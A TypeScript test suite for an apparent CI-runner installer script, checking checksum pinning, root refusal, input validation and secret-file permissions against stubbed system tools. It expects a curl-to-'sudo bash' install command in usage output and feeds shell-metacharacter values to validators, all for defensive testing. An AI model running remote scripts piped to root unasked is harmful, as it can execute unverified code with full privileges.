      embedded.equals(repoScript),
      "regenerate with: pnpm --filter @erainfra/backend embed-firecracker-provisioner",
    ).toBe(true);
    expect(createHash("sha256").update(repoScript).digest("hex")).toBe(
      FIRECRACKER_HOST_PROVISIONER_SHA256,
    );
    // A whole-snapshot discard on teardown stalls the pool long enough to fail
    // the next boot's root-drive attach (ubuntu0, 2026-11-10).
    expect(repoScript.toString("utf8")).toMatch(/^\s*discard_blocks = false$/m);
  });

  // The provisioner refuses to install the runtime service without its unit file beside it, so a
  // worker-host install that carried only the provisioner would march to the last step and stop
  // there — which is exactly how this gap was found, on the first real host.
  it("embeds deploy/systemd/runner-center-runtime.service byte for byte", () => {
    const repoUnit = readFileSync(
      path.resolve(
        import.meta.dirname,
        "..",
        "..",
        "..",
        "deploy",
        "systemd",
        "runner-center-runtime.service",
      ),
    );
    const embedded = Buffer.from(FIRECRACKER_RUNTIME_UNIT_B64.replaceAll("\n", ""), "base64");
    expect(
      embedded.equals(repoUnit),
      "regenerate with: pnpm --filter @erainfra/backend embed-firecracker-provisioner",
    ).toBe(true);
    expect(createHash("sha256").update(repoUnit).digest("hex")).toBe(
      FIRECRACKER_RUNTIME_UNIT_SHA256,
    );
    const script = renderInstallScript(SITE_URL, CURRENT);
    expect(script).toContain("systemd/runner-center-runtime.service");
    expect(script).toContain(FIRECRACKER_RUNTIME_UNIT_B64);
    expect(script).toContain(FIRECRACKER_RUNTIME_UNIT_SHA256);
  });

  it("prints usage without needing root", () => {
    const sandbox = createSandbox(CURRENT);
    const result = run(sandbox, ["--role", "worker-host", "--help"]);
    expect(result.status, result.stderr).toBe(0);
    expect(result.stdout).toContain("one ephemeral Firecracker microVM per CI job");
    expect(result.stdout).toContain("DESTROY");
  });

  it("refuses an unpinned deployment while the operator is still unprivileged", () => {
    const sandbox = createSandbox(CURRENT); // CURRENT pins no archive checksum
    const result = run(sandbox, ["--role", "worker-host"]);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("pins no agent release");
    expect(result.stderr).not.toContain("must run as root");
  });

  it("refuses to run unprivileged, and names the sudo command", () => {
    const sandbox = createSandbox({ ...CURRENT, sha256: "a".repeat(64) });
    const result = run(sandbox, ["--role", "worker-host"]);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("must run as root");
    expect(result.stderr).toContain(`${SITE_URL}/install | sudo bash -s -- --role worker-host`);
  });

  it("refuses a pool below the provisioner's floor before asking for root", () => {
    const sandbox = createSandbox(CURRENT);
    const result = run(sandbox, ["--role", "worker-host", "--pool-gib", "8"]);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("at least 32 GiB");
  });

  it("refuses half a device pair, and a device pair mixed with pool flags", () => {
    const sandbox = createSandbox(CURRENT);
    const half = run(sandbox, ["--role", "worker-host", "--data-device", "/dev/x"]);
    expect(half.status).toBe(1);
    expect(half.stderr).toContain("--data-device needs --meta-device");

    const mixed = run(sandbox, [
      "--role",
      "worker-host",
      "--data-device",
      "/dev/x",
      "--meta-device",
      "/dev/y",
      "--pool-gib",
      "64",
    ]);
    expect(mixed.status).toBe(1);
    expect(mixed.stderr).toContain("not both");
  });

  /** Fake root: id reports uid 0 and uname reports Linux, so the role runs to the handoff. */
  function grantWorkerHostRoot(sandbox: Sandbox) {
    writeExecutable(path.join(sandbox.root, "bin", "id"), `#!/usr/bin/env bash\nprintf '0\\n'\n`);
    writeExecutable(
      path.join(sandbox.root, "bin", "uname"),
      `#!/usr/bin/env bash\ncase "$1" in -m) printf 'x86_64\\n' ;; *) printf 'Linux\\n' ;; esac\n`,
    );
  }

  // The full path, to the exact seam where the real provisioner takes over: the pinned archive is
  // downloaded and verified, the runtime inside is staged, the embedded provisioner decodes and
  // passes its own checksum, and the forwarded --pool-dir reaches it — proven by the provisioner
  // itself refusing the relative path with its own voice, before it touches the machine.
  it("verifies the pinned archive and hands the runtime to the real provisioner", () => {
    const sandbox = createSandbox(CURRENT);
    const published = publishRelease(sandbox, CURRENT, "worker-host deep");
    repin(sandbox, { ...CURRENT, sha256: published.sha256 });
    grantWorkerHostRoot(sandbox);

    const result = run(sandbox, [
      "--role",
      "worker-host",
      "--pool-dir",
      "relative/never-absolute",
      "--worker-user",
      "operator",
    ]);
    expect(result.status).not.toBe(0);
    expect(result.stdout).toContain(
      "Verified the agent archive against the checksum pinned by this EraInfra deployment",
    );
    expect(result.stderr).toContain("error: --pool-dir must be an absolute path");
  });

  // --update names no storage, so the provisioner's own refusal of an unprovisioned host proves the
  // flag arrived: a dropped flag would start a full provisioning run on a live Worker.
  it("hands --update to the provisioner without a storage choice", () => {
    const sandbox = createSandbox(CURRENT);
    const published = publishRelease(sandbox, CURRENT, "worker-host update");
    repin(sandbox, { ...CURRENT, sha256: published.sha256 });
    grantWorkerHostRoot(sandbox);

    const result = run(sandbox, ["--role", "worker-host", "--update"]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain("--update needs a host this script provisioned");

    const mixed = run(sandbox, ["--role", "worker-host", "--update", "--pool-gib", "64"]);
    expect(mixed.status).toBe(1);
    expect(mixed.stderr).toContain("--update keeps the storage this host was provisioned with");
  });

  it("refuses an archive that does not match the pin, before any provisioning", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "worker-host tamper");
    repin(sandbox, { ...CURRENT, sha256: "b".repeat(64) });
    grantWorkerHostRoot(sandbox);

    const result = run(sandbox, ["--role", "worker-host"]);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("Agent archive checksum verification failed");
    expect(result.stderr).toContain("Nothing was installed");
  });
});

// /install --role controller. Every privileged path goes through sudo, which grantRoot redirects
// under the sandbox, so these tests reach the systemd branch without writing /etc or /usr/local on
// the machine running them. Each run passes --no-prompt: a suite started from a terminal would
// otherwise inherit it, and a prompt would hang the test instead of exercising the refusal.

/** A stand-in for the controller binary: it answers `version` the way the real one does. */
function fakeController(version: string) {
  return `#!/usr/bin/env bash\nif [ "$1" = version ]; then printf 'runner-center-controller ${version}\\n'; fi\n`;
}

/** Where the sandbox's sudo puts an absolute path. */
function under(sandbox: Sandbox, absolute: string) {
  return path.join(sandbox.sudoRoot, absolute);
}

/** The env file the Worker installer writes, holding the Worker's machine credential. */
function writeWorkerEnv(envFile: string, token: string) {
  writeFileSync(envFile, `CONVEX_URL=https://example.convex.cloud\nMACHINE_TOKEN=${token}\n`);
}

function repoFile(...segments: string[]) {
  return readFileSync(path.resolve(import.meta.dirname, "..", "..", "..", ...segments));
}

// Most of these run the real installer two or three times, as root, against a stubbed systemd.
// Alone each takes a few seconds; under `pnpm check`, with every package's suite running at once,
// one took 46 s. The budget is for that contention, not for anything the installer waits on.
describe("--role controller", { timeout: 120_000 }, () => {
  const PROFILE = "erainfra-4vcpu-ubuntu-2404";
  const UNIT = `runner-center-controller@${PROFILE}`;
  const IMAGE = `ghcr.io/owner/image@sha256:${"c".repeat(64)}`;
  const ASSET = controllerAssetName("linux-x86_64");
  const SECRETS_DIR = `/etc/runner-center/secrets/${PROFILE}`;

  const CONTROLLER_SYSTEMCTL_STUB = `#!/usr/bin/env bash
printf '%s\\n' "$*" >> "$RC_TEST_SERVICE_LOG"
case "$1" in
  list-units)
    if [ -f "$RC_TEST_ACTIVE_UNITS" ]; then
      while read -r unit; do
        printf '%s loaded active running EraInfra scale-set controller\\n' "$unit"
      done < "$RC_TEST_ACTIVE_UNITS"
    fi
    ;;
  is-active)
    for unit in "$@"; do :; done
    if [ -f "$RC_TEST_FAILING_UNITS" ] && grep -qx "$unit" "$RC_TEST_FAILING_UNITS"; then exit 3; fi
    ;;
esac
exit 0
`;

  /** A Linux x86_64 host where the operator can sudo, with the account tools stubbed and logged. */
  function controllerSandbox(release: AgentRelease = CURRENT) {
    const sandbox = createSandbox(release);
    grantRoot(sandbox);
    const bin = path.join(sandbox.root, "bin");
    writeExecutable(
      path.join(bin, "uname"),
      `#!/usr/bin/env bash\ncase "$1" in -m) printf 'x86_64\\n' ;; *) printf 'Linux\\n' ;; esac\n`,
    );
    writeExecutable(path.join(bin, "systemctl"), CONTROLLER_SYSTEMCTL_STUB);
    writeExecutable(path.join(bin, "sleep"), "#!/usr/bin/env bash\nexit 0\n");
    writeExecutable(path.join(bin, "getent"), "#!/usr/bin/env bash\nexit 2\n");
    for (const tool of ["useradd", "chgrp"]) {
      writeExecutable(
        path.join(bin, tool),
        `#!/usr/bin/env bash\nprintf '${tool} %s\\n' "$*" >> "$RC_TEST_ACCOUNT_LOG"\n`,
      );
    }
    writeExecutable(
      path.join(bin, "journalctl"),
      `#!/usr/bin/env bash\nprintf 'journal for %s\\n' "$2"\n`,
    );
    const secrets = path.join(sandbox.fixtures, "secrets");
    mkdirSync(secrets, { recursive: true });
    writeFileSync(path.join(secrets, "controller-token"), "ctl-token-value\n");
    writeFileSync(path.join(secrets, "github-app.pem"), "-----BEGIN PRIVATE KEY-----\nkey\n");
    writeFileSync(path.join(secrets, "cache-key"), "k".repeat(32));
    return { sandbox, secrets };
  }

  function publishController(sandbox: Sandbox, release: AgentRelease, body: string) {
    const published = path.join(sandbox.fixtures, ASSET);
    writeFileSync(published, body);
    route(
      sandbox,
      `https://github.com/${release.repo}/releases/download/v${release.version}/${ASSET}`,
      published,
    );
    return { sha256: createHash("sha256").update(body).digest("hex"), binaryPath: published };
  }

  function pinnedController(digest: string): AgentRelease {
    return { ...CURRENT, controller: { "linux-x86_64": digest } };
  }

  /** A sandbox whose script pins the published controller 1.4.2. */
  function readyToInstall() {
    const { sandbox, secrets } = controllerSandbox();
    const published = publishController(sandbox, CURRENT, fakeController("1.4.2"));
    repin(sandbox, pinnedController(published.sha256));
    return { sandbox, secrets, published };
  }

  function ctlRun(sandbox: Sandbox, args: readonly string[], env: Record<string, string> = {}) {
    const options = spawnOptions(sandbox);
    return spawnSync("bash", [sandbox.scriptPath, "--role", "controller", "--no-prompt", ...args], {
      ...options,
      env: {
        ...options.env,
        RC_TEST_ACCOUNT_LOG: path.join(sandbox.root, "account.log"),
        RC_TEST_ACTIVE_UNITS: path.join(sandbox.root, "active-units"),
        RC_TEST_FAILING_UNITS: path.join(sandbox.root, "failing-units"),
        ...env,
      },
    });
  }

  function installArgs(secrets: string, extra: readonly string[] = []) {
    return [
      "--profile",
      PROFILE,
      "--github-config-url",
      "https://github.com/owner/repo",
      "--executor",
      "firecracker",
      "--image-release",
      IMAGE,
      "--max-runners",
      "4",
      "--controller-token-file",
      path.join(secrets, "controller-token"),
      "--github-app-client-id",
      "Iv1.abc",
      "--github-app-installation-id",
      "42",
      "--github-app-private-key-file",
      path.join(secrets, "github-app.pem"),
      ...extra,
    ];
  }

  const binaryPath = (sandbox: Sandbox) =>
    under(sandbox, "/usr/local/lib/runner-center/runner-center-controller");
  const envPath = (sandbox: Sandbox) =>
    under(sandbox, `/etc/runner-center/profiles/${PROFILE}.env`);
  const serviceLog = (sandbox: Sandbox) =>
    readLog(path.join(sandbox.root, "service.log")).trimEnd().split("\n");

  it("embeds deploy/systemd/runner-center-controller@.service byte for byte", () => {
    const repoUnit = repoFile("deploy", "systemd", "runner-center-controller@.service");
    const embedded = Buffer.from(CONTROLLER_UNIT_B64.replaceAll("\n", ""), "base64");
    expect(
      embedded.equals(repoUnit),
      "regenerate with: pnpm --filter @erainfra/backend embed-controller-unit",
    ).toBe(true);
    expect(createHash("sha256").update(repoUnit).digest("hex")).toBe(CONTROLLER_UNIT_SHA256);
    expect(renderInstallScript(SITE_URL, CURRENT)).toContain(CONTROLLER_UNIT_B64);
  });

  it("names the published asset for every pinned target", () => {
    expect(CONTROLLER_TARGETS.map(controllerAssetName)).toEqual([
      "runner-center-controller-linux-x86_64",
      "runner-center-controller-linux-arm64",
    ]);
  });

  it("prints usage without needing root", () => {
    const sandbox = createSandbox(CURRENT);
    const result = ctlRun(sandbox, ["--help"]);
    expect(result.status, result.stderr).toBe(0);
    expect(result.stdout).toContain("runner-center-controller@NAME");
    expect(readLog(path.join(sandbox.root, "sudo.log"))).toBe("");
  });

  it("refuses an unpinned deployment while the operator is still unprivileged", () => {
    const { sandbox, secrets } = controllerSandbox(); // CURRENT pins no controller
    const result = ctlRun(sandbox, installArgs(secrets));
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("pins no controller build for linux-x86_64");
    expect(readLog(path.join(sandbox.root, "sudo.log"))).toBe("");
  });

  it("refuses a host target this deployment pins no digest for", () => {
    const { sandbox, secrets } = controllerSandbox();
    repin(sandbox, { ...CURRENT, controller: { "linux-arm64": "a".repeat(64) } });
    const result = ctlRun(sandbox, installArgs(secrets));
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("pins no controller build for linux-x86_64");
    expect(readLog(sandbox.curlLog)).toBe("");
  });

  it("lists every missing setting when there is no terminal to ask on", () => {
    const { sandbox } = readyToInstall();
    const result = ctlRun(sandbox, []);
    expect(result.status).toBe(1);
    for (const flag of [
      "--profile",
      "--github-config-url",
      "--executor",
      "--image-release",
      "--controller-token-file",
      "--github-token-file",
    ]) {
      expect(result.stderr).toContain(flag);
    }
    expect(existsSync(binaryPath(sandbox))).toBe(false);
  });

  it("refuses bad values before writing anything", () => {
    const { sandbox, secrets } = readyToInstall();
    const cases: [string[], RegExp][] = [
      [["--profile", "Bad_Name"], /Profile name Bad_Name must be lowercase/],
      [["--profile", "two--hyphens"], /single hyphens/],
      [["--image-release", "ghcr.io/owner/image:latest"], /must be immutable/],
      [["--labels", "a b"], /no spaces, quotes/],
      [["--worker-labels", "gpu nvme"], /no spaces, quotes/],
      [["--scale-set-name", "it's"], /no spaces, quotes/],
      [["--runner-group", "$HOME"], /no spaces, quotes/],
      [["--max-runners", "four"], /--max-runners must be a whole number/],
      [["--executor", "kvm"], /--executor must be/],
      [["--worker-env-file", "relative.env"], /--worker-env-file must be an absolute path/],
      [["--github-token-file", path.join(secrets, "controller-token")], /not both/],
    ];
    for (const [override, message] of cases) {
      const result = ctlRun(sandbox, [...installArgs(secrets), ...override]);
      expect(result.status, override.join(" ")).toBe(1);
      expect(result.stderr, override.join(" ")).toMatch(message);
    }
    expect(readLog(path.join(sandbox.root, "sudo.log"))).toBe("");
    expect(readLog(sandbox.curlLog)).toBe("");
  });

  it("installs the verified binary, the unit, a root-only env file and group-readable secrets", () => {
    const { sandbox, secrets } = readyToInstall();
    const result = ctlRun(
      sandbox,
      installArgs(secrets, [
        "--cache-facts-url",
        "https://cache.example/facts",
        "--cache-signing-key-file",
        path.join(secrets, "cache-key"),
        "--worker-labels",
        "gpu,nvme",
      ]),
    );
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(result.stdout).toContain(
      `Verified ${ASSET} against the checksum pinned by this EraInfra deployment`,
    );

    expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(fakeController("1.4.2"));
    expect(statSync(binaryPath(sandbox)).mode & 0o777).toBe(0o755);
    const unit = under(sandbox, "/etc/systemd/system/runner-center-controller@.service");
    expect(
      readFileSync(unit).equals(repoFile("deploy", "systemd", "runner-center-controller@.service")),
    ).toBe(true);

    const env = readFileSync(envPath(sandbox), "utf8");
    expect(statSync(envPath(sandbox)).mode & 0o777).toBe(0o600);
    expect(env).toMatch(/^RC_CONVEX_URL=https:\/\/example\.convex\.site$/m);
    expect(env).toMatch(new RegExp(`^RC_PROFILE=${PROFILE}$`, "m"));
    expect(env).toMatch(/^RC_EXECUTOR=firecracker$/m);
    expect(env).toMatch(/^RC_MAX_RUNNERS=4$/m);
    expect(env).toMatch(/^RC_GITHUB_APP_INSTALLATION_ID=42$/m);
    expect(env).toMatch(/^RC_WORKER_LABELS=gpu,nvme$/m);
    expect(env).toContain(`RC_CONTROLLER_TOKEN_FILE=${SECRETS_DIR}/controller-token\n`);
    expect(env).toContain(`RC_GITHUB_APP_PRIVATE_KEY_FILE=${SECRETS_DIR}/github-app.pem\n`);
    expect(env).toContain(`RC_CACHE_SIGNING_KEY_FILE=${SECRETS_DIR}/cache-signing-key\n`);
    // Only the keys given: the controller's own defaults stand for the rest.
    expect(env).not.toMatch(/^RC_VCPUS=/m);
    expect(env).not.toMatch(/^RC_GITHUB_TOKEN_FILE=/m);
    // Secrets are paths, never values.
    expect(env).not.toContain("ctl-token-value");
    expect(env).not.toContain("PRIVATE KEY");

    const token = under(sandbox, `${SECRETS_DIR}/controller-token`);
    expect(readFileSync(token, "utf8")).toBe("ctl-token-value\n");
    expect(statSync(token).mode & 0o777).toBe(0o640);
    expect(statSync(under(sandbox, `${SECRETS_DIR}/github-app.pem`)).mode & 0o777).toBe(0o640);

    // Each secret is created restricted, filled, then opened to the service account's group, and
    // the env file is created 0600 before anything is written into it.
    const sudo = readLog(path.join(sandbox.root, "sudo.log")).trimEnd().split("\n");
    const created = sudo.indexOf(`install -m 0600 /dev/null ${SECRETS_DIR}/controller-token`);
    const filled = sudo.findIndex(
      (line) => line.startsWith("cp ") && line.endsWith(`${SECRETS_DIR}/controller-token`),
    );
    const opened = sudo.indexOf(`chmod 0640 ${SECRETS_DIR}/controller-token`);
    expect(created, sudo.join(" / ")).toBeGreaterThanOrEqual(0);
    expect(created).toBeLessThan(filled);
    expect(filled).toBeLessThan(opened);
    const envFile = `/etc/runner-center/profiles/${PROFILE}.env`;
    expect(sudo.indexOf(`install -m 0600 /dev/null ${envFile}`)).toBeGreaterThanOrEqual(0);
    expect(sudo.indexOf(`install -m 0600 /dev/null ${envFile}`)).toBeLessThan(
      sudo.indexOf(`tee ${envFile}`),
    );

    const account = readLog(path.join(sandbox.root, "account.log"));
    expect(account).toMatch(
      /^useradd --system --user-group --no-create-home .* runner-center-controller$/m,
    );
    expect(account).toContain(
      `chgrp runner-center-controller ${sandbox.sudoRoot}${SECRETS_DIR}/controller-token`,
    );

    const service = serviceLog(sandbox);
    const enabled = service.indexOf(`enable --now ${UNIT}`);
    expect(enabled).toBeGreaterThan(service.indexOf("daemon-reload"));
    expect(service.indexOf(`restart ${UNIT}`)).toBeGreaterThan(enabled);
    expect(service).toContain(`is-active --quiet ${UNIT}`);
  });

  it("installs nothing when the bytes do not match the pin, and leaves an installed binary alone", () => {
    const { sandbox, secrets } = controllerSandbox();
    publishController(sandbox, CURRENT, fakeController("1.4.2"));
    repin(sandbox, pinnedController("0".repeat(64)));
    mkdirSync(path.dirname(binaryPath(sandbox)), { recursive: true });
    writeExecutable(binaryPath(sandbox), fakeController("1.3.0"));

    const result = ctlRun(sandbox, installArgs(secrets));
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("Controller checksum verification failed");
    expect(result.stderr).toContain("Nothing was installed");
    expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(fakeController("1.3.0"));
    expect(existsSync(envPath(sandbox))).toBe(false);
    expect(readLog(path.join(sandbox.root, "service.log"))).toBe("");
  });

  it("verifies a --source install exactly as a release install, and refuses corrupted bytes", () => {
    const { sandbox, secrets, published } = readyToInstall();
    const corrupted = path.join(sandbox.fixtures, "corrupted-controller");
    writeFileSync(corrupted, `${fakeController("1.4.2")}#\n`);
    const refused = ctlRun(sandbox, installArgs(secrets, ["--source", `file://${corrupted}`]));
    expect(refused.status).toBe(1);
    expect(refused.stderr).toContain("Controller checksum verification failed");
    expect(existsSync(binaryPath(sandbox))).toBe(false);

    const result = ctlRun(
      sandbox,
      installArgs(secrets, ["--source", `file://${published.binaryPath}`]),
    );
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(fakeController("1.4.2"));
    expect(readLog(sandbox.curlLog)).not.toContain(ASSET);
  });

  // deploy-control-plane.md stages both hosts' binaries the same way and passes the directory, so
  // the one command picks linux-arm64 on oracle-singapore-1 (aarch64) and linux-x86_64 elsewhere.
  it("reads the asset for the host's CPU from a --source directory", () => {
    const { sandbox, secrets } = controllerSandbox();
    writeExecutable(
      path.join(sandbox.root, "bin", "uname"),
      `#!/usr/bin/env bash\ncase "$1" in -m) printf 'aarch64\\n' ;; *) printf 'Linux\\n' ;; esac\n`,
    );
    const staged = path.join(sandbox.fixtures, "staged");
    mkdirSync(staged, { recursive: true });
    const arm = fakeController("1.4.2-arm64");
    const x86 = fakeController("1.4.2-x86_64");
    writeFileSync(path.join(staged, controllerAssetName("linux-arm64")), arm);
    writeFileSync(path.join(staged, controllerAssetName("linux-x86_64")), x86);
    const [x86Sha, armSha] = [x86, arm].map((body) =>
      createHash("sha256").update(body).digest("hex"),
    );
    repin(sandbox, {
      ...CURRENT,
      controller: { "linux-x86_64": x86Sha, "linux-arm64": armSha },
    });

    const result = ctlRun(sandbox, installArgs(secrets, ["--source", `file://${staged}/`]));
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(result.stdout).toContain(`Verified ${controllerAssetName("linux-arm64")}`);
    expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(arm);
    expect(readLog(sandbox.curlLog)).not.toContain("runner-center-controller-");
  });

  it("keeps an existing env file unless --reconfigure is given", () => {
    const { sandbox, secrets } = readyToInstall();
    mkdirSync(path.dirname(envPath(sandbox)), { recursive: true });
    writeFileSync(envPath(sandbox), "RC_PROFILE=hand-written\n", { mode: 0o600 });

    const kept = ctlRun(sandbox, installArgs(secrets));
    expect(kept.status, `${kept.stdout}\n${kept.stderr}`).toBe(0);
    expect(kept.stderr).toContain("rerun with --reconfigure");
    expect(readFileSync(envPath(sandbox), "utf8")).toBe("RC_PROFILE=hand-written\n");
    // A kept Profile still gets the verified binary and a restart onto it.
    expect(readFileSync(binaryPath(sandbox), "utf8")).toBe(fakeController("1.4.2"));
    expect(serviceLog(sandbox)).toContain(`restart ${UNIT}`);

    // Only --profile is needed to refresh a Profile this host already serves.
    const refreshed = ctlRun(sandbox, ["--profile", PROFILE]);
    expect(refreshed.status, `${refreshed.stdout}\n${refreshed.stderr}`).toBe(0);

    const replaced = ctlRun(sandbox, installArgs(secrets, ["--reconfigure"]));
    expect(replaced.status, `${replaced.stdout}\n${replaced.stderr}`).toBe(0);
    expect(readFileSync(envPath(sandbox), "utf8")).toMatch(
      new RegExp(`^RC_PROFILE=${PROFILE}$`, "m"),
    );
    expect(statSync(envPath(sandbox)).mode & 0o777).toBe(0o600);
  });

  it("leaves a Worker host's files exactly as they were", () => {
    const { sandbox, secrets } = readyToInstall();
    const seeded: [string, string, number][] = [
      ["/usr/local/lib/runner-center/runner-center-runtime", "#!/bin/sh\n# runtime\n", 0o755],
      ["/etc/runner-center/runtime.env", "RC_RUNTIME=1\n", 0o600],
      ["/etc/systemd/system/runner-center-runtime.service", "[Unit]\n", 0o644],
    ];
    for (const [file, contents, mode] of seeded) {
      mkdirSync(path.dirname(under(sandbox, file)), { recursive: true });
      writeFileSync(under(sandbox, file), contents);
      chmodSync(under(sandbox, file), mode);
    }
    // Unusual directory modes, so a chmod of a shared directory would show.
    chmodSync(under(sandbox, "/etc/runner-center"), 0o751);
    chmodSync(under(sandbox, "/usr/local/lib/runner-center"), 0o751);

    const result = ctlRun(sandbox, installArgs(secrets));
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    for (const [file, contents, mode] of seeded) {
      expect(readFileSync(under(sandbox, file), "utf8"), file).toBe(contents);
      expect(statSync(under(sandbox, file)).mode & 0o777, file).toBe(mode);
    }
    expect(statSync(under(sandbox, "/etc/runner-center")).mode & 0o777).toBe(0o751);
    expect(statSync(under(sandbox, "/usr/local/lib/runner-center")).mode & 0o777).toBe(0o751);
    expect(serviceLog(sandbox).join("\n")).not.toContain("runner-center-runtime");
    expect(readLog(path.join(sandbox.root, "account.log"))).not.toMatch(/ runner-center$/m);
  });

  // A standby on a Worker signs in with the Worker's machine credential (ADR 0014). The Worker's
  // account is modeled as "worker", whose home getent reports as a directory in the sandbox, so
  // the SUDO_USER default is exercised exactly as it resolves on a real host.
  const WORKER_TOKEN = "0123456789abcdef0123456789ABCDEF";
  const MACHINE_TOKEN_PATH = `${SECRETS_DIR}/machine-token`;
  const AS_WORKER = { SUDO_USER: "worker" };

  function workerHost(sandbox: Sandbox, token = WORKER_TOKEN) {
    const home = path.join(sandbox.root, "worker-home");
    const envFile = path.join(home, ".runner-center", "agent", ".env");
    mkdirSync(path.dirname(envFile), { recursive: true });
    writeWorkerEnv(envFile, token);
    writeExecutable(
      path.join(sandbox.root, "bin", "getent"),
      [
        "#!/usr/bin/env bash",
        `if [ "$1" = passwd ] && [ "$2" = worker ]; then printf 'worker:x:1000:1000::%s:/bin/bash\\n' '${home}'; exit 0; fi`,
        "exit 2",
        "",
      ].join("\n"),
    );
    return envFile;
  }

  function secretsWritten(sandbox: Sandbox) {
    const directory = under(sandbox, SECRETS_DIR);
    return existsSync(directory) ? readdirSync(directory).toSorted() : [];
  }

  /** Nothing of the Profile, the binary or the unit is on the host. */
  function expectNothingWritten(sandbox: Sandbox) {
    expect(existsSync(envPath(sandbox))).toBe(false);
    expect(existsSync(binaryPath(sandbox))).toBe(false);
    expect(existsSync(under(sandbox, SECRETS_DIR))).toBe(false);
    expect(readLog(path.join(sandbox.root, "service.log"))).toBe("");
  }

  it("installs a standby from a Worker env file, with the Worker's token and nothing else", () => {
    const { sandbox, secrets } = readyToInstall();
    const workerEnv = workerHost(sandbox);
    const result = ctlRun(sandbox, [
      "--profile",
      PROFILE,
      "--worker-env-file",
      workerEnv,
      "--cache-facts-url",
      "https://cache.example/facts",
      "--cache-signing-key-file",
      path.join(secrets, "cache-key"),
    ]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);

    expect(readFileSync(envPath(sandbox), "utf8")).toBe(
      [
        `# Written by ${SITE_URL}/install --role controller. Rerun it with --reconfigure to replace this file.`,
        "# A standby on a Worker: it reads its Profile and GitHub credentials from the control plane.",
        `RC_CONVEX_URL=${SITE_URL}`,
        `RC_PROFILE=${PROFILE}`,
        `RC_MACHINE_TOKEN_FILE=${MACHINE_TOKEN_PATH}`,
        "RC_CACHE_FACTS_URL=https://cache.example/facts",
        `RC_CACHE_SIGNING_KEY_FILE=${SECRETS_DIR}/cache-signing-key`,
        "",
      ].join("\n"),
    );
    expect(statSync(envPath(sandbox)).mode & 0o777).toBe(0o600);

    // The token alone, not the Worker's whole env file, restricted then opened to the group.
    const token = under(sandbox, MACHINE_TOKEN_PATH);
    expect(readFileSync(token, "utf8")).toBe(WORKER_TOKEN);
    expect(statSync(token).mode & 0o777).toBe(0o640);
    expect(readLog(path.join(sandbox.root, "account.log"))).toContain(
      `chgrp runner-center-controller ${sandbox.sudoRoot}${MACHINE_TOKEN_PATH}`,
    );
    const sudo = readLog(path.join(sandbox.root, "sudo.log")).trimEnd().split("\n");
    const created = sudo.indexOf(`install -m 0600 /dev/null ${MACHINE_TOKEN_PATH}`);
    expect(created, sudo.join(" / ")).toBeGreaterThanOrEqual(0);
    expect(created).toBeLessThan(sudo.indexOf(`tee ${MACHINE_TOKEN_PATH}`));
    expect(sudo.indexOf(`tee ${MACHINE_TOKEN_PATH}`)).toBeLessThan(
      sudo.indexOf(`chmod 0640 ${MACHINE_TOKEN_PATH}`),
    );

    // No controller token and no GitHub credential on the host.
    expect(secretsWritten(sandbox)).toEqual(["cache-signing-key", "machine-token"]);
    // The token never reaches a command line or the output.
    expect(sudo.join("\n")).not.toContain(WORKER_TOKEN);
    expect(result.stdout + result.stderr).not.toContain(WORKER_TOKEN);

    expect(result.stdout).toContain(`${UNIT} is running the controller 1.4.2 as a standby`);
    expect(result.stdout).toContain(
      "It takes the Profile's lease when no other controller holds it; the dashboard's Profiles table shows its status.",
    );
    expect(serviceLog(sandbox)).toContain(`restart ${UNIT}`);
  });

  it("finds the Worker env file in the sudo user's home, and never in root's", () => {
    const { sandbox } = readyToInstall();
    workerHost(sandbox);
    const asRoot = ctlRun(sandbox, ["--profile", PROFILE], { SUDO_USER: "root" });
    expect(asRoot.status).toBe(1);
    expect(asRoot.stderr).toContain("--controller-token-file");
    expectNothingWritten(sandbox);

    const result = ctlRun(sandbox, ["--profile", PROFILE], AS_WORKER);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(readFileSync(envPath(sandbox), "utf8")).toBe(
      [
        `# Written by ${SITE_URL}/install --role controller. Rerun it with --reconfigure to replace this file.`,
        "# A standby on a Worker: it reads its Profile and GitHub credentials from the control plane.",
        `RC_CONVEX_URL=${SITE_URL}`,
        `RC_PROFILE=${PROFILE}`,
        `RC_MACHINE_TOKEN_FILE=${MACHINE_TOKEN_PATH}`,
        "",
      ].join("\n"),
    );
    expect(readFileSync(under(sandbox, MACHINE_TOKEN_PATH), "utf8")).toBe(WORKER_TOKEN);
    expect(secretsWritten(sandbox)).toEqual(["machine-token"]);
  });

  it("refuses Profile and GitHub settings on a standby, and writes nothing", () => {
    const { sandbox, secrets } = readyToInstall();
    const workerEnv = workerHost(sandbox);
    const viaFlag = ctlRun(sandbox, [
      "--profile",
      PROFILE,
      "--worker-env-file",
      workerEnv,
      "--executor",
      "firecracker",
      "--github-token-file",
      path.join(secrets, "github-app.pem"),
    ]);
    expect(viaFlag.status).toBe(1);
    expect(viaFlag.stderr).toContain(
      "reads the Profile and GitHub credentials from the control plane",
    );
    expect(viaFlag.stderr).toContain("Remove --executor --github-token-file");
    expect(viaFlag.stderr).toContain("--controller-token-file");
    expectNothingWritten(sandbox);

    // The dedicated-host flags minus the controller token, on a Worker found through sudo.
    const dedicatedArgs = installArgs(secrets);
    const tokenFlag = dedicatedArgs.indexOf("--controller-token-file");
    dedicatedArgs.splice(tokenFlag, 2);
    const viaSudo = ctlRun(sandbox, dedicatedArgs, AS_WORKER);
    expect(viaSudo.status).toBe(1);
    expect(viaSudo.stderr).toContain(
      "Remove --github-config-url --executor --image-release --max-runners --github-app-client-id --github-app-installation-id --github-app-private-key-file",
    );
    expectNothingWritten(sandbox);
  });

